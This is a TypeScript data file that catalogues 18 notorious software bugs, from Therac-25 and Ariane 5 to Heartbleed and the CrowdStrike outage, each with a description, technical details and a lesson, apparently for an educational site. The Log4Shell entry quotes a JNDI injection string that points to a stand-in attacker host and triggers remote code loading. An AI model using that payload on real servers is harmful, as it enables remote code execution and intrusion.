export interface Bug {
  id: string;
  name: string;
  year: number;
  severity: "critical" | "high" | "medium";
  category: string;
  impact: string;
  cost?: string;
  casualties?: number;
  description: string;
  technicalDetails: string;
  lesson: string;
  icon: string;
}

export const bugs: Bug[] = [
  {
    id: "therac-25",
    name: "Therac-25 Radiation Overdose",
    year: 1985,
    severity: "critical",
    category: "Medical",
    impact: "6 patients received massive radiation overdoses",
    casualties: 3,
    description: "A race condition in the Therac-25 radiation therapy machine caused it to deliver lethal doses of radiation. The bug occurred when operators typed commands faster than the software could process them.",
    technicalDetails: "The machine had two modes: electron beam (safe) and X-ray (powerful). A race condition allowed the high-energy beam to fire without the required safety equipment in place when operators quickly corrected input errors.",
    lesson: "Never assume software is safe. Medical devices need hardware interlocks, not just software checks.",
    icon: "☢️"
  },
  {
    id: "ariane-5",
    name: "Ariane 5 Flight 501",
    year: 1996,
    severity: "critical",
    category: "Aerospace",
    impact: "Rocket self-destructed 37 seconds after launch",
    cost: "$370 million",
    description: "The European Space Agency's Ariane 5 rocket exploded because a 64-bit floating point number was converted to a 16-bit signed integer, causing an overflow.",
    technicalDetails: "The inertial reference system software was reused from Ariane 4. Ariane 5's faster trajectory produced a horizontal velocity value too large for the 16-bit variable, causing a processor exception that was interpreted as flight data.",
    lesson: "Code reuse requires careful analysis. What worked before may fail in new contexts.",
    icon: "🚀"
  },
  {
    id: "y2k",
    name: "Y2K Bug",
    year: 2000,
    severity: "high",
    category: "Infrastructure",
    impact: "Global panic and $300B+ in remediation",
    cost: "$300+ billion",
    description: "Programmers in the 60s-80s used two digits for years to save memory. As 2000 approached, systems risked interpreting '00' as 1900, potentially causing widespread failures.",
    technicalDetails: "Date fields stored as 'YY' instead of 'YYYY'. Financial calculations, utility systems, and embedded devices all faced potential failures. Massive remediation efforts prevented catastrophe.",
    lesson: "Short-term optimizations create long-term debt. Always consider how your code will age.",
    icon: "📅"
  },
  {
    id: "pentium-fdiv",
    name: "Intel Pentium FDIV Bug",
    year: 1994,
    severity: "medium",
    category: "Hardware",
    impact: "Intel recalled processors, $475M write-off",
    cost: "$475 million",
    description: "The Pentium processor's floating-point division unit returned incorrect results for certain rare calculations due to a lookup table error.",
    technicalDetails: "Five entries were missing from a 1,066-entry lookup table used for SRT division. The error affected only specific dividend/divisor combinations, occurring roughly once in 9 billion random divisions.",
    lesson: "Even rare bugs matter. Users discovered the flaw, not Intel's testing.",
    icon: "💻"
  },
  {
    id: "knight-capital",
    name: "Knight Capital Trading Glitch",
    year: 2012,
    severity: "critical",
    category: "Finance",
    impact: "Company lost $440M in 45 minutes",
    cost: "$440 million",
    description: "A software deployment gone wrong caused Knight Capital's trading algorithms to execute millions of erroneous trades in 45 minutes, nearly bankrupting the company.",
    technicalDetails: "New code repurposed an old flag that triggered dormant code from 8 years prior. The deployment was inconsistent across servers, causing some to run old code that bought high and sold low at maximum speed.",
    lesson: "Dead code is dangerous. Deployment procedures must be bulletproof. Kill switches are essential.",
    icon: "📉"
  },
  {
    id: "heartbleed",
    name: "Heartbleed",
    year: 2014,
    severity: "critical",
    category: "Security",
    impact: "500,000+ websites vulnerable",
    description: "A buffer over-read bug in OpenSSL's heartbeat extension allowed attackers to read server memory, potentially exposing passwords, private keys, and sensitive data.",
    technicalDetails: "The TLS heartbeat extension didn't validate the length field in heartbeat requests. Attackers could request up to 64KB of server memory by claiming their payload was larger than it actually was.",
    lesson: "Security-critical code needs rigorous review. Memory-safe languages prevent entire bug classes.",
    icon: "💔"
  },
  {
    id: "log4shell",
    name: "Log4Shell (Log4j)",
    year: 2021,
    severity: "critical",
    category: "Security",
    impact: "Millions of applications vulnerable worldwide",
    description: "A remote code execution vulnerability in Apache Log4j allowed attackers to execute arbitrary code on servers by simply sending a specially crafted log message.",
    technicalDetails: "Log4j's message lookup substitution feature parsed JNDI URLs in log messages. Attackers could inject ${jndi:ldap://evil.com/exploit} strings that caused servers to load and execute remote code.",
    lesson: "Logging libraries shouldn't execute code. Principle of least privilege applies everywhere.",
    icon: "🪵"
  },
  {
    id: "mars-climate",
    name: "Mars Climate Orbiter",
    year: 1999,
    severity: "critical",
    category: "Aerospace",
    impact: "Spacecraft lost, $327.6M mission failure",
    cost: "$327.6 million",
    description: "NASA's Mars Climate Orbiter was destroyed because one team used metric units while another used imperial units for thrust calculations.",
    technicalDetails: "Lockheed Martin's ground software produced thrust data in pound-force seconds. NASA's navigation system expected newton seconds. The discrepancy caused the orbiter to enter Mars' atmosphere too low.",
    lesson: "Interface contracts must be explicit. Never assume units or formats match.",
    icon: "🔴"
  },
  {
    id: "gangnam-style",
    name: "Gangnam Style YouTube Overflow",
    year: 2014,
    severity: "medium",
    category: "Web",
    impact: "YouTube had to upgrade view counter",
    description: "PSY's 'Gangnam Style' became the first YouTube video to exceed 2,147,483,647 views, overflowing YouTube's 32-bit signed integer view counter.",
    technicalDetails: "YouTube stored view counts as signed 32-bit integers (max: 2^31 - 1). When Gangnam Style exceeded this limit, the counter would have gone negative. Google upgraded to 64-bit integers.",
    lesson: "Plan for success. Today's 'impossible' number is tomorrow's routine.",
    icon: "🎵"
  },
  {
    id: "northeast-blackout",
    name: "Northeast Blackout of 2003",
    year: 2003,
    severity: "critical",
    category: "Infrastructure",
    impact: "55 million people without power",
    cost: "$6 billion",
    description: "A race condition in FirstEnergy's alarm system prevented operators from seeing warnings about overloaded power lines, leading to a cascading failure across the northeastern US and Canada.",
    technicalDetails: "The XA/21 energy management system had a race condition that caused the alarm subsystem to stall. Operators were blind to the developing crisis for over an hour as lines overheated and failed.",
    lesson: "Monitoring systems must be resilient. Silent failures are the most dangerous.",
    icon: "💡"
  },
  {
    id: "2038-problem",
    name: "Year 2038 Problem",
    year: 2038,
    severity: "high",
    category: "Infrastructure",
    impact: "Pending - systems storing time as 32-bit integers will overflow",
    description: "On January 19, 2038 at 03:14:07 UTC, Unix time will overflow the 32-bit signed integer limit, potentially causing system failures worldwide.",
    technicalDetails: "Unix epoch time counts seconds since 1970-01-01 as a signed 32-bit integer. The maximum value (2,147,483,647) corresponds to 2038-01-19 03:14:07 UTC. After this, times wrap to negative (1901).",
    lesson: "Y2K taught us nothing. Many embedded systems still use 32-bit time.",
    icon: "⏰"
  },
  {
    id: "cloudbleed",
    name: "Cloudbleed",
    year: 2017,
    severity: "critical",
    category: "Security",
    impact: "Private data leaked from millions of websites",
    description: "A buffer overflow in Cloudflare's HTML parser caused random chunks of memory—including passwords and private keys—to be included in HTTP responses and cached by search engines.",
    technicalDetails: "A pointer error in the new HTML parser caused it to read past the end of a buffer. The leaked data appeared in responses to unrelated requests and was indexed by search engines.",
    lesson: "Memory safety bugs in infrastructure affect everyone. Parser code is security-critical.",
    icon: "☁️"
  },
  {
    id: "morris-worm",
    name: "Morris Worm",
    year: 1988,
    severity: "high",
    category: "Security",
    impact: "First major internet worm, 6,000+ computers infected",
    cost: "$100,000 - $10 million",
    description: "Robert Morris created a worm to gauge the size of the internet. A bug in the reinfection logic caused it to spread uncontrollably, crashing roughly 10% of internet-connected computers.",
    technicalDetails: "The worm exploited buffer overflows in fingerd and sendmail, plus weak passwords. A bug made it reinfect already-infected machines repeatedly, causing them to slow to a crawl.",
    lesson: "Even well-intentioned code can cause harm. Always have a kill switch.",
    icon: "🪱"
  },
  {
    id: "at-t-crash",
    name: "AT&T Network Collapse",
    year: 1990,
    severity: "critical",
    category: "Telecom",
    impact: "60,000 people lost phone service for 9 hours",
    cost: "$60 million",
    description: "A single line of buggy code in a software update caused AT&T's entire long-distance network to crash in a cascading failure.",
    technicalDetails: "A 'break' statement was placed inside an 'if' clause instead of a 'switch' statement. When one switch reset, it sent a message that caused neighboring switches to reset, creating a chain reaction.",
    lesson: "One misplaced keyword can bring down national infrastructure. Code review is essential.",
    icon: "📞"
  },
  {
    id: "patriot-missile",
    name: "Patriot Missile Clock Drift",
    year: 1991,
    severity: "critical",
    category: "Military",
    impact: "28 soldiers killed when missile failed to intercept",
    casualties: 28,
    description: "During the Gulf War, a Patriot missile battery failed to intercept an Iraqi Scud missile due to accumulated floating-point errors in the system clock.",
    technicalDetails: "The system tracked time as 0.1-second increments stored as a 24-bit integer. After 100 hours of operation, the accumulated error was 0.34 seconds—enough to miscalculate the Scud's position by 600 meters.",
    lesson: "Floating-point errors accumulate. Safety-critical systems need regular recalibration.",
    icon: "🎯"
  },
  {
    id: "equifax",
    name: "Equifax Data Breach",
    year: 2017,
    severity: "critical",
    category: "Security",
    impact: "147 million people's personal data exposed",
    cost: "$1.4 billion",
    description: "Hackers exploited an unpatched Apache Struts vulnerability to steal sensitive personal data including Social Security numbers from nearly half of all Americans.",
    technicalDetails: "CVE-2017-5638 was a remote code execution vulnerability in Apache Struts' file upload parser. Equifax knew about the patch but failed to apply it for months.",
    lesson: "Patch your systems. Known vulnerabilities are the most dangerous.",
    icon: "🔓"
  },
  {
    id: "toyota-unintended",
    name: "Toyota Unintended Acceleration",
    year: 2009,
    severity: "critical",
    category: "Automotive",
    impact: "Linked to 89 deaths, massive recalls",
    casualties: 89,
    cost: "$3 billion",
    description: "Toyota vehicles experienced unintended acceleration events. While initially blamed on floor mats, software analysis revealed 'spaghetti code' with thousands of global variables and inadequate safety checks.",
    technicalDetails: "The throttle control software had 11,000+ global variables, violated MISRA coding standards, and lacked adequate watchdog timers. Stack overflow could cause the throttle to stick open.",
    lesson: "Safety-critical software demands engineering discipline. Complexity kills.",
    icon: "🚗"
  },
  {
    id: "windows-bsod-crowdstrike",
    name: "CrowdStrike Global Outage",
    year: 2024,
    severity: "critical",
    category: "Infrastructure",
    impact: "8.5 million Windows devices crashed worldwide",
    cost: "$5+ billion",
    description: "A faulty update to CrowdStrike's Falcon sensor caused Windows machines worldwide to enter an infinite boot loop, grounding flights and disrupting hospitals, banks, and businesses.",
    technicalDetails: "A configuration update contained a logic error that caused the kernel-mode driver to access invalid memory. Since the driver loaded during boot, affected machines couldn't start Windows.",
    lesson: "Kernel-mode software needs extreme caution. Staged rollouts are essential for security software.",
    icon: "🪟"
  }
];

export const categories = [...new Set(bugs.map(b => b.category))];
